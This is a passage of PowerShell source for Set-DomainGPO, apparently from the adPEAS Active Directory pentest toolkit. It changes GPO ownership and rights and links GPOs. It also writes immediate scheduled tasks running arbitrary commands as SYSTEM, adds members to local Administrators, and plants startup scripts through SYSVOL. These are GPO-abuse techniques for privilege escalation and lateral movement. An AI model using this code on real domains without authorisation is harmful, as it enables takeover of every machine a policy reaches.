                            DistinguishedName = $GPODN
                            NewOwner = $Owner
                            Success = $true
                            Message = "Owner successfully changed"
                            SYSVOLSynced = $null  # Will be updated after SYSVOL sync
                        }

                        if (-not $PassThru) {
                            Show-Line "Successfully changed owner of GPO '$GPOName' to: $Owner" -Class Hint
                        }
                    } catch {
                        throw "Failed to set owner: $_"
                    }
                }

                'GrantRights' {
                    Write-Log "[Set-DomainGPO] Granting $GrantRights rights to $Principal on: $GPOName"

                    try {
                        $Result = Set-DomainObject -Identity $GPODN -GrantACE -Principal $Principal -Rights $GrantRights @ConnectionParams

                        # Check for explicit failure or null result
                        if ($null -eq $Result) {
                            throw "Set-DomainObject returned no result - operation may have failed silently"
                        }
                        if ($Result -is [PSCustomObject] -and $Result.PSObject.Properties['Success'] -and -not $Result.Success) {
                            throw "Set-DomainObject failed: $($Result.Message)"
                        }
                        if ($Result -eq $false) {
                            throw "Set-DomainObject returned false"
                        }

                        # Store result for later (after SYSVOL sync)
                        $Script:_GrantRightsResult = [PSCustomObject]@{
                            Operation = "GrantRights"
                            GPO = $GPOName
                            DistinguishedName = $GPODN
                            Principal = $Principal
                            Rights = $GrantRights
                            Success = $true
                            Message = "Rights successfully granted"
                            SYSVOLSynced = $null  # Will be updated after SYSVOL sync
                        }

                        if (-not $PassThru) {
                            Show-Line "Successfully granted $GrantRights to $Principal on GPO: $GPOName" -Class Hint
                        }
                    } catch {
                        throw "Failed to grant rights: $_"
                    }
                }

                'LinkGPO' {
                    Write-Log "[Set-DomainGPO] Linking GPO '$GPOName' to: $LinkTo"

                    try {
                        # Verify target OU/Domain/Site exists
                        $TargetObject = @(Get-DomainObject -Identity $LinkTo @ConnectionParams)[0]
                        if (-not $TargetObject) {
                            throw "Target object '$LinkTo' not found"
                        }

                        $TargetDN = $TargetObject.distinguishedName
                        Write-Log "[Set-DomainGPO] Found target: $TargetDN"

                        # Read current gPLink from target OU via Invoke-LDAPSearch
                        $TargetLDAPResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$(Escape-LDAPFilterDN -DistinguishedName $TargetDN))" -Properties @('gPLink') -SizeLimit 1)[0]
                        $currentGPLink = if ($TargetLDAPResult -and $TargetLDAPResult.gPLink) { $TargetLDAPResult.gPLink } else { $null }
                        Write-Log "[Set-DomainGPO] Current gPLink: $currentGPLink"

                        # Build GPO LDAP path for gPLink
                        # Extract GUID from GPO DN: CN={GUID},CN=Policies,CN=System,DC=...
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Build the gPLink entry: [LDAP://CN={GUID},CN=Policies,CN=System,DC=domain,DC=com;Options]
                        $GPOLDAPPath = "LDAP://$GPODN"

                        # Calculate link options: 0=Enabled, 1=Disabled, 2=Enforced, 3=Disabled+Enforced
                        $linkOptions = 0
                        if (-not $LinkEnabled -and -not $LinkEnforced) {
                            # Default: Enabled
                            $linkOptions = 0
                        }
                        if ($LinkEnforced) {
                            $linkOptions = $linkOptions -bor 2
                        }
                        # Note: -LinkEnabled is default behavior, so we only set bit 0 (Disabled) if explicitly needed
                        # Currently we don't have a -LinkDisabled parameter, so links are always enabled

                        $newGPLinkEntry = "[$GPOLDAPPath;$linkOptions]"

                        # Check if GPO is already linked
                        if ($currentGPLink -and $currentGPLink -match [regex]::Escape($GPOGUID)) {
                            throw "GPO '$GPOName' is already linked to '$TargetDN'. Use -UnlinkFrom first to remove existing link."
                        }

                        # Append to existing gPLink (prepend for higher precedence - first GPO wins)
                        $newGPLink = if ($currentGPLink) {
                            "$newGPLinkEntry$currentGPLink"
                        } else {
                            $newGPLinkEntry
                        }

                        Write-Log "[Set-DomainGPO] New gPLink: $newGPLink"

                        # Set the new gPLink value via ModifyRequest
                        $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                        $ModifyRequest.DistinguishedName = $TargetDN
                        $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                        $Modification.Name = "gPLink"
                        $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                        $Modification.Add($newGPLink) | Out-Null
                        $ModifyRequest.Modifications.Add($Modification) | Out-Null
                        $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                        if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                            throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                        }

                        $linkStatusText = if ($LinkEnforced) { "Enforced" } else { "Enabled" }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "LinkGPO"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                TargetDN = $TargetDN
                                LinkStatus = $linkStatusText
                                LinkOptions = $linkOptions
                                Success = $true
                                Message = "GPO successfully linked"
                            }
                        } else {
                            Show-Line "Successfully linked GPO '$GPOName' to '$TargetDN' (Status: $linkStatusText)" -Class Hint
                        }

                    } catch {
                        throw "Failed to link GPO: $_"
                    }
                }

                'UnlinkGPO' {
                    Write-Log "[Set-DomainGPO] Unlinking GPO '$GPOName' from: $UnlinkFrom"

                    try {
                        # Verify target OU/Domain/Site exists
                        $TargetObject = @(Get-DomainObject -Identity $UnlinkFrom @ConnectionParams)[0]
                        if (-not $TargetObject) {
                            throw "Target object '$UnlinkFrom' not found"
                        }

                        $TargetDN = $TargetObject.distinguishedName
                        Write-Log "[Set-DomainGPO] Found target: $TargetDN"

                        # Read current gPLink from target OU via Invoke-LDAPSearch
                        $TargetLDAPResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$(Escape-LDAPFilterDN -DistinguishedName $TargetDN))" -Properties @('gPLink') -SizeLimit 1)[0]
                        $currentGPLink = if ($TargetLDAPResult -and $TargetLDAPResult.gPLink) { $TargetLDAPResult.gPLink } else { $null }
                        Write-Log "[Set-DomainGPO] Current gPLink: $currentGPLink"

                        if (-not $currentGPLink) {
                            throw "No GPO links found on '$TargetDN'"
                        }

                        # Extract GUID from GPO DN
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Check if GPO is actually linked
                        if ($currentGPLink -notmatch [regex]::Escape($GPOGUID)) {
                            throw "GPO '$GPOName' is not linked to '$TargetDN'"
                        }

                        # Remove the GPO link entry from gPLink
                        # gPLink format: [LDAP://CN={GUID},...;Options][LDAP://CN={GUID2},...;Options]
                        # Pattern to match: [LDAP://...{GUID}...;digit]
                        $removePattern = '\[LDAP://[^]]*' + [regex]::Escape($GPOGUID) + '[^]]*;\d+\]'
                        $newGPLink = [regex]::Replace($currentGPLink, $removePattern, '', [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)

                        Write-Log "[Set-DomainGPO] New gPLink after removal: $newGPLink"

                        # Set the new gPLink value (or clear if empty) via ModifyRequest
                        $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                        $ModifyRequest.DistinguishedName = $TargetDN
                        $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                        $Modification.Name = "gPLink"
                        if ([string]::IsNullOrWhiteSpace($newGPLink)) {
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Delete
                        } else {
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newGPLink) | Out-Null
                        }
                        $ModifyRequest.Modifications.Add($Modification) | Out-Null
                        $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                        if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                            throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "UnlinkGPO"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                TargetDN = $TargetDN
                                Success = $true
                                Message = "GPO successfully unlinked"
                            }
                        } else {
                            Show-Line "Successfully unlinked GPO '$GPOName' from '$TargetDN'" -Class Hint
                        }

                    } catch {
                        throw "Failed to unlink GPO: $_"
                    }
                }

                'SyncSYSVOL' {
                    # Standalone SYSVOL sync - just sync without other modifications
                    Write-Log "[Set-DomainGPO] Standalone SYSVOL synchronization for: $GPOName"

                    $syncResult = Sync-GPOSYSVOLPermissions -GPODN $GPODN -GPOName $GPOName -Credential $Credential

                    if ($PassThru) {
                        return $syncResult
                    } elseif ($syncResult.Success) {
                        Show-Line "Successfully synchronized SYSVOL permissions for GPO '$GPOName'" -Class Hint
                    } else {
                        throw $syncResult.Message
                    }
                }

                'AddScheduledTask' {
                    Write-Log "[Set-DomainGPO] Adding Immediate Scheduled Task to GPO: $GPOName"

                    try {
                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Prepare variables for closure
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $taskNameVal = $TaskName
                        $taskCommandVal = $TaskCommand
                        $taskArgumentsVal = $TaskArguments
                        $taskRunAsVal = $TaskRunAs
                        $taskAuthorOverride = $TaskAuthor  # Optional: if empty, auto-detect from session
                        $taskChangedVal = Format-adPEASDate (Get-Date) 'yyyy-MM-dd HH:mm:ss'

                        # Use Invoke-SMBAccess to create ScheduledTasks.xml
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO Scheduled Task" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail
                            $machinePrefsPath = Join-Path $gpoBasePath "Machine\Preferences\ScheduledTasks"

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Create folder structure
                            if (-not (Test-Path $machinePrefsPath)) {
                                $null = New-Item -Path $machinePrefsPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            $scheduledTasksXmlPath = Join-Path $machinePrefsPath "ScheduledTasks.xml"

                            # Generate unique task UID
                            $taskUID = "{$([System.Guid]::NewGuid().ToString().ToUpper())}"

                            # Determine principal, runAs, and logonType based on TaskRunAs
                            $propertiesRunAs = ""
                            $propertiesLogonType = ""
                            $principalXml = ""

                            switch ($taskRunAsVal) {
                                'SYSTEM' {
                                    $propertiesRunAs = "NT AUTHORITY\SYSTEM"
                                    $propertiesLogonType = "S4U"
                                    $principalXml = @"
          <Principal id="Author">
            <UserId>NT AUTHORITY\SYSTEM</UserId>
            <LogonType>S4U</LogonType>
            <RunLevel>HighestAvailable</RunLevel>
          </Principal>
"@
                                }
                                'Users' {
                                    $propertiesRunAs = "S-1-5-32-545"
                                    $propertiesLogonType = "InteractiveToken"
                                    $principalXml = @"
          <Principal id="Author">
            <GroupId>S-1-5-32-545</GroupId>
            <RunLevel>LeastPrivilege</RunLevel>
          </Principal>
"@
                                }
                                'Interactive' {
                                    $propertiesRunAs = ""
                                    $propertiesLogonType = "InteractiveToken"
                                    $principalXml = @"
          <Principal id="Author">
            <LogonType>InteractiveToken</LogonType>
            <RunLevel>LeastPrivilege</RunLevel>
          </Principal>
"@
                                }
                            }

                            # Determine task author: use current session user or fall back to domain\Administrator
                            $taskAuthorVal = if ($taskAuthorOverride) {
                                $taskAuthorOverride
                            } elseif ($Script:LDAPContext -and $Script:LDAPContext.UserName) {
                                "$domainName\$($Script:LDAPContext.UserName)"
                            } else {
                                "$domainName\Administrator"
                            }

                            # Build single task entry XML.
                            #
                            # StartBoundary is %LocalTimeXmlEx%, the Preferences variable GPMC
                            # writes for an immediate task: each client fills in its own local
                            # time when it applies the policy (see Split-GPOTaskBoundary in
                            # Get-GPOScheduledTasks). It used to be the operator's wall clock
                            # without an offset, which the client reads as its own local time -
                            # a client six hours behind the operator started the task six hours
                            # late. Before that it went through the host culture's calendar, and
                            # on a Thai regional format the trigger was written as year 2569.
                            $taskEntryXml = @"
  <ImmediateTaskV2 clsid="{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}" name="$([System.Security.SecurityElement]::Escape($taskNameVal))" image="0" changed="$taskChangedVal" uid="$taskUID">
    <Properties action="C" name="$([System.Security.SecurityElement]::Escape($taskNameVal))" runAs="$propertiesRunAs" logonType="$propertiesLogonType">
      <Task version="1.2">
        <RegistrationInfo>
          <Author>$([System.Security.SecurityElement]::Escape($taskAuthorVal))</Author>
          <Description>GPO-deployed immediate task</Description>
        </RegistrationInfo>
        <Principals>
$principalXml
        </Principals>
        <Settings>
          <IdleSettings>
            <Duration>PT10M</Duration>
            <WaitTimeout>PT1H</WaitTimeout>
            <StopOnIdleEnd>true</StopOnIdleEnd>
            <RestartOnIdle>false</RestartOnIdle>
          </IdleSettings>
          <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
          <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
          <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
          <AllowHardTerminate>true</AllowHardTerminate>
          <StartWhenAvailable>true</StartWhenAvailable>
          <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
          <AllowStartOnDemand>true</AllowStartOnDemand>
          <Enabled>true</Enabled>
          <Hidden>false</Hidden>
          <RunOnlyIfIdle>false</RunOnlyIfIdle>
          <WakeToRun>false</WakeToRun>
          <ExecutionTimeLimit>PT72H</ExecutionTimeLimit>
          <Priority>7</Priority>
          <DeleteExpiredTaskAfter>PT0S</DeleteExpiredTaskAfter>
        </Settings>
        <Triggers>
          <TimeTrigger>
            <StartBoundary>%LocalTimeXmlEx%</StartBoundary>
            <Enabled>true</Enabled>
          </TimeTrigger>
        </Triggers>
        <Actions>
          <Exec>
            <Command>$([System.Security.SecurityElement]::Escape($taskCommandVal))</Command>
            <Arguments>$([System.Security.SecurityElement]::Escape($taskArgumentsVal))</Arguments>
          </Exec>
        </Actions>
      </Task>
    </Properties>
  </ImmediateTaskV2>
"@

                            # Create or update ScheduledTasks.xml (append to existing)
                            if (Test-Path $scheduledTasksXmlPath) {
                                # Append to existing file using XmlDocument for robust parsing
                                $xmlDoc = & $readXml $scheduledTasksXmlPath
                                $fragment = $xmlDoc.CreateDocumentFragment()
                                $fragment.InnerXml = $taskEntryXml
                                $xmlDoc.ScheduledTasks.AppendChild($fragment) | Out-Null
                                $xmlDoc.Save($scheduledTasksXmlPath)
                            } else {
                                # Create new file
                                $newContent = @"
<?xml version="1.0" encoding="utf-8"?>
<ScheduledTasks clsid="{CC63F200-7309-4ba0-B154-A71CD118DBCC}">
$taskEntryXml
</ScheduledTasks>
"@
                                Set-Content -Path $scheduledTasksXmlPath -Value $newContent -Encoding UTF8 -Force -ErrorAction Stop
                            }

                            & $logger "[Set-DomainGPO] Created/updated ScheduledTasks.xml at: $scheduledTasksXmlPath"

                            return @{
                                Success = $true
                                XMLPath = $scheduledTasksXmlPath
                                TaskUID = $taskUID
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to create ScheduledTasks.xml via SMB"
                        }

                        # Update GPO machine extensions in AD (Scheduled Tasks CSE)
                        # {AADCED64-746C-4633-A97C-D61349046527} = GP Preference CSE
                        # {CAB54552-DEEA-4691-817E-ED4A4D1AFC72} = Scheduled Tasks
                        $machineExtensions = "[{00000000-0000-0000-0000-000000000000}{CAB54552-DEEA-4691-817E-ED4A4D1AFC72}][{AADCED64-746C-4633-A97C-D61349046527}{CAB54552-DEEA-4691-817E-ED4A4D1AFC72}]"
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCMachineExtensionNames) { $gpoResult.gPCMachineExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch 'CAB54552-DEEA-4691-817E-ED4A4D1AFC72') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $machineExtensions } else { $machineExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCMachineExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCMachineExtensionNames with ScheduledTasks extension"
                        }

                        # Increment GPO version
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementMachine -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "AddScheduledTask"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                TaskName = $TaskName
                                TaskCommand = $TaskCommand
                                TaskArguments = $TaskArguments
                                TaskRunAs = $TaskRunAs
                                TaskUID = $smbResult.TaskUID
                                XMLPath = $smbResult.XMLPath
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "Scheduled Task added successfully"
                            }
                        } else {
                            Show-Line "Successfully added Immediate Scheduled Task to GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Task Name:" $TaskName
                            Show-KeyValue "Command:" $TaskCommand
                            Show-KeyValue "Arguments:" $TaskArguments
                            Show-KeyValue "Run As:" $TaskRunAs
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to add Scheduled Task: $_"
                    }
                }

                'AddLocalGroupMember' {
                    Write-Log "[Set-DomainGPO] Adding Local Group Member to GPO: $GPOName"

                    try {
                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Resolve LocalGroup to SID if it's a well-known name
                        $localGroupSID = switch ($LocalGroup.ToLower()) {
                            'administrators' { 'S-1-5-32-544' }
                            'remote desktop users' { 'S-1-5-32-555' }
                            'backup operators' { 'S-1-5-32-551' }
                            'power users' { 'S-1-5-32-547' }
                            'users' { 'S-1-5-32-545' }
                            'guests' { 'S-1-5-32-546' }
                            default {
                                if ($LocalGroup -match '^S-1-') { $LocalGroup } else { $null }
                            }
                        }

                        if (-not $localGroupSID) {
                            # Use the name directly if not a well-known group
                            $localGroupSID = $LocalGroup
                            Write-Log "[Set-DomainGPO] Using group name directly: $LocalGroup"
                        }

                        # Resolve member SID
                        $memberSID = $null
                        if ($MemberToAdd -match '^S-1-') {
                            $memberSID = $MemberToAdd
                        } else {
                            # Try to resolve via AD. Get-DomainObject (no -Raw) already converts
                            # objectSid from its LDAP byte[] form to the S-1-... string via
                            # ConvertFrom-LDAPAttribute - it must not be re-wrapped through the
                            # SecurityIdentifier(byte[], int) constructor, which throws on a string.
                            $memberObj = @(Get-DomainObject -Identity $MemberToAdd @ConnectionParams)[0]
                            if ($memberObj -and $memberObj.objectSid) {
                                $memberSID = $memberObj.objectSid
                            }
                        }

                        if (-not $memberSID) {
                            throw "Could not resolve member '$MemberToAdd' to SID. Provide DOMAIN\user format or SID."
                        }

                        # Prepare variables for closure
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $localGroupVal = $localGroupSID
                        $localGroupName = $LocalGroup
                        $memberSIDVal = $memberSID
                        $memberNameVal = $MemberToAdd

                        # Use Invoke-SMBAccess to create/update Groups.xml
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $groupChangedVal = Format-adPEASDate (Get-Date) 'yyyy-MM-dd HH:mm:ss'
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO Local Group Member" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail
                            $machinePrefsPath = Join-Path $gpoBasePath "Machine\Preferences\Groups"

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Create folder structure
                            if (-not (Test-Path $machinePrefsPath)) {
                                $null = New-Item -Path $machinePrefsPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            $groupsXmlPath = Join-Path $machinePrefsPath "Groups.xml"

                            # Generate unique group UID
                            $groupUID = "{$([System.Guid]::NewGuid().ToString().ToUpper())}"

                            # Build single group entry XML
                            $groupEntryXml = @"
  <Group clsid="{6D4A79E4-529C-4481-ABD0-F5BD7EA93BA7}" name="$([System.Security.SecurityElement]::Escape($localGroupName)) (built-in)" image="2" changed="$groupChangedVal" uid="$groupUID">
    <Properties action="U" newName="" description="" deleteAllUsers="0" deleteAllGroups="0" removeAccounts="0" groupSid="$localGroupVal" groupName="$([System.Security.SecurityElement]::Escape($localGroupName)) (built-in)">
      <Members>
        <Member name="$([System.Security.SecurityElement]::Escape($memberNameVal))" action="ADD" sid="$memberSIDVal"/>
      </Members>
    </Properties>
  </Group>
"@

                            # Create or update Groups.xml (append to existing)
                            if (Test-Path $groupsXmlPath) {
                                # Append to existing file using XmlDocument for robust parsing
                                $xmlDoc = & $readXml $groupsXmlPath
                                $fragment = $xmlDoc.CreateDocumentFragment()
                                $fragment.InnerXml = $groupEntryXml
                                $xmlDoc.Groups.AppendChild($fragment) | Out-Null
                                $xmlDoc.Save($groupsXmlPath)
                            } else {
                                # Create new file
                                $newContent = @"
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}">
$groupEntryXml
</Groups>
"@
                                Set-Content -Path $groupsXmlPath -Value $newContent -Encoding UTF8 -Force -ErrorAction Stop
                            }

                            & $logger "[Set-DomainGPO] Created/updated Groups.xml at: $groupsXmlPath"

                            return @{
                                Success = $true
                                XMLPath = $groupsXmlPath
                                GroupUID = $groupUID
                            }
                        }.GetNewClosure()

                        if (-not $smbResult -or -not $smbResult.Success) {
                            throw "Failed to create Groups.xml via SMB"
                        }

                        # Update GPO machine extensions in AD (Local Users and Groups CSE)
                        # {17D89FEC-5C44-4972-B12D-241CAEF74509} = Local Users and Groups
                        $machineExtensions = "[{00000000-0000-0000-0000-000000000000}{17D89FEC-5C44-4972-B12D-241CAEF74509}][{AADCED64-746C-4633-A97C-D61349046527}{17D89FEC-5C44-4972-B12D-241CAEF74509}]"
                        $gpoResult = @(Invoke-LDAPSearch -Filter "(distinguishedName=$GPODN)" -Properties @('gPCMachineExtensionNames') -SizeLimit 1)[0]
                        $currentExtensions = if ($gpoResult -and $gpoResult.gPCMachineExtensionNames) { $gpoResult.gPCMachineExtensionNames } else { $null }
                        if (-not $currentExtensions -or $currentExtensions -notmatch '17D89FEC-5C44-4972-B12D-241CAEF74509') {
                            $newExtensions = if ($currentExtensions) { $currentExtensions + $machineExtensions } else { $machineExtensions }
                            $ModifyRequest = New-Object System.DirectoryServices.Protocols.ModifyRequest
                            $ModifyRequest.DistinguishedName = $GPODN
                            $Modification = New-Object System.DirectoryServices.Protocols.DirectoryAttributeModification
                            $Modification.Name = "gPCMachineExtensionNames"
                            $Modification.Operation = [System.DirectoryServices.Protocols.DirectoryAttributeOperation]::Replace
                            $Modification.Add($newExtensions) | Out-Null
                            $ModifyRequest.Modifications.Add($Modification) | Out-Null
                            $Response = $Script:LdapConnection.SendRequest($ModifyRequest)
                            if ($Response.ResultCode -ne [System.DirectoryServices.Protocols.ResultCode]::Success) {
                                throw "LDAP ModifyRequest failed: $($Response.ResultCode) - $($Response.ErrorMessage)"
                            }
                            Write-Log "[Set-DomainGPO] Updated gPCMachineExtensionNames with LocalGroups extension"
                        }

                        # Increment GPO version
                        $versionResult = Update-GPOVersion -GPODN $GPODN -GPOName $GPOName -Credential $Credential -IncrementMachine -WriteLocation $writeLoc
                        if (-not $versionResult.Success) {
                            Write-adPEASWarning "[Set-DomainGPO] GPO version increment failed: $($versionResult.Message)"
                        }

                        if ($PassThru) {
                            return [PSCustomObject]@{
                                Operation = "AddLocalGroupMember"
                                GPO = $GPOName
                                GPOGUID = $GPOGUID
                                LocalGroup = $LocalGroup
                                LocalGroupSID = $localGroupSID
                                MemberToAdd = $MemberToAdd
                                MemberSID = $memberSID
                                XMLPath = $smbResult.XMLPath
                                NewVersion = $versionResult.NewVersion
                                Success = $true
                                Message = "Local Group Member added successfully"
                            }
                        } else {
                            Show-Line "Successfully added member to local group via GPO '$GPOName'" -Class Hint
                            Show-KeyValue "Local Group:" "$LocalGroup ($localGroupSID)"
                            Show-KeyValue "Member Added:" "$MemberToAdd ($memberSID)"
                            Show-KeyValue "GPO Version:" $versionResult.NewVersion
                        }

                    } catch {
                        throw "Failed to add Local Group Member: $_"
                    }
                }

                'AddStartupScript' {
                    Write-Log "[Set-DomainGPO] Adding Startup Script to GPO: $GPOName"

                    try {
                        # Validate parameters
                        if (-not $ScriptPath -and -not $ScriptContent) {
                            throw "Either -ScriptPath or -ScriptContent must be specified"
                        }

                        if ($ScriptContent -and -not $ScriptName) {
                            throw "-ScriptName must be specified when using -ScriptContent"
                        }

                        # Determine script content and name
                        $scriptContentToWrite = $null
                        $scriptFileName = $null

                        if ($ScriptPath) {
                            if (-not (Test-Path $ScriptPath)) {
                                throw "Script file not found: $ScriptPath"
                            }
                            # Default code page in, as Set-Content writes it out: every character of a
                            # script without a byte order mark keeps its bytes (measured).
                            $scriptContentToWrite = Get-Content -Path $ScriptPath -Raw
                            $scriptFileName = if ($ScriptName) { $ScriptName } else { Split-Path $ScriptPath -Leaf }
                        } else {
                            $scriptContentToWrite = $ScriptContent
                            $scriptFileName = $ScriptName
                        }

                        # Extract GPO GUID
                        $GPOGUID = if ($GPODN -match 'CN=(\{[0-9A-Fa-f\-]{36}\})') { $Matches[1] } else { $null }
                        if (-not $GPOGUID) {
                            throw "Could not extract GUID from GPO DN: $GPODN"
                        }

                        # Prepare variables for closure
                        $domainName = $Script:LDAPContext.Domain
                        $gpoGuid = $GPOGUID
                        $scriptFileNameVal = $scriptFileName
                        $scriptContentVal = $scriptContentToWrite
                        $scriptParamsVal = $ScriptParameters

                        # Use Invoke-SMBAccess to create script and scripts.ini
                        Assert-GPOWriteLocation -WriteLocation $writeLoc -Quiet:$PassThru
                        $gpoRelativeTail = $writeLoc.RelativeTail
                        $gpoUNCRoot = $writeLoc.UNCRoot
                        $smbResult = Invoke-SMBAccess -UNCPath $gpoUNCRoot -Description "Create GPO Startup Script" -ErrorHandling Stop -ScriptBlock {
                            param($basePath)

                            $gpoBasePath = Join-Path $basePath $gpoRelativeTail
                            $machineScriptsPath = Join-Path $gpoBasePath "Machine\Scripts\Startup"

                            if (-not (Test-Path $gpoBasePath)) {
                                throw "SYSVOL folder not found: $gpoBasePath"
                            }

                            # Create folder structure
                            if (-not (Test-Path $machineScriptsPath)) {
                                $null = New-Item -Path $machineScriptsPath -ItemType Directory -Force -ErrorAction Stop
                            }

                            # Write script file
                            $scriptFilePath = Join-Path $machineScriptsPath $scriptFileNameVal
                            Set-Content -Path $scriptFilePath -Value $scriptContentVal -Force -ErrorAction Stop

                            # Create/update scripts.ini in Machine\Scripts folder
                            $scriptsIniPath = Join-Path $gpoBasePath "Machine\Scripts\scripts.ini"

                            # Read existing or create new
                            $scriptsIniContent = ""
                            $nextIndex = 0

                            if (Test-Path $scriptsIniPath) {
                                # Default code page in, as Set-Content writes it out: every entry already
                                # in an ini without a byte order mark keeps its bytes (measured).
                                $scriptsIniContent = Get-Content -Path $scriptsIniPath -Raw
                                # Find highest index ONLY within [Startup] section
                                if ($scriptsIniContent -match '\[Startup\]([^\[]+)') {
                                    $startupContent = $Matches[1]
                                    $indexMatches = [regex]::Matches($startupContent, '(\d+)CmdLine')
                                    foreach ($m in $indexMatches) {
                                        $idx = [int]$m.Groups[1].Value
                                        if ($idx -ge $nextIndex) { $nextIndex = $idx + 1 }
                                    }
                                }
                            }

                            # Append startup script entry
                            $startupSection = @"

[Startup]
${nextIndex}CmdLine=$scriptFileNameVal
${nextIndex}Parameters=$scriptParamsVal
"@

                            if ($scriptsIniContent -match '\[Startup\]') {
                                # Append to existing [Startup] section using string manipulation
                                # (avoids regex replacement issues with $ in filenames/parameters)
                                $newEntry = "${nextIndex}CmdLine=$scriptFileNameVal`r`n${nextIndex}Parameters=$scriptParamsVal`r`n"
                                $startupIdx = $scriptsIniContent.IndexOf('[Startup]')
                                # Find end of [Startup] section (next [ or end of string)
                                $afterStartup = $startupIdx + '[Startup]'.Length
                                $nextSectionIdx = $scriptsIniContent.IndexOf('[', $afterStartup)
                                if ($nextSectionIdx -eq -1) {
                                    # [Startup] is last section - append at end
                                    $scriptsIniContent = $scriptsIniContent.TrimEnd() + "`r`n" + $newEntry
